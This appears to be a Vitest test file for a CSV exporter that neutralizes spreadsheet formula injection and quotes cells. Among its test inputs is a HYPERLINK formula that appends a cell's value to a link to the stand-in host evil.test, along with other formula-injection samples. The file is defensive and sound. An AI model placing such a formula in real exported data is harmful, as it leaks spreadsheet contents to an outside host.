import { describe, expect, it } from "vitest";

import { csvCell, csvOf, neutralize } from "./csv";

describe("csv", () => {
  it("neutralizes cells a spreadsheet reads as formulas", () => {
    for (const s of ["=1+1", "+1", "-2", "@SUM(1)", "\tx", "\rx", '=HYPERLINK("https://evil.test/?"&B2,"Open")']) {
      expect(neutralize(s)).toBe(`'${s}`);
    }
    for (const s of ["Anna", "1-2", "a=b", "", "'quoted"]) {
      expect(neutralize(s)).toBe(s);
    }
  });
  it("quotes after neutralizing", () => {
    expect(csvCell('=HYPERLINK("x","y")')).toBe(`"'=HYPERLINK(""x"",""y"")"`);
    expect(csvCell("Acme, Inc")).toBe('"Acme, Inc"');
    expect(csvCell("@SUM(1)")).toBe("'@SUM(1)");
    expect(csvCell("\tx")).toBe(`"'\tx"`);
  });
  it("builds a file", () => {
    expect(csvOf(["Name", "Title"], [["=cmd", "-1"], ["Anna", "CTO"]])).toBe("Name,Title\n'=cmd,'-1\nAnna,CTO");
  });
});
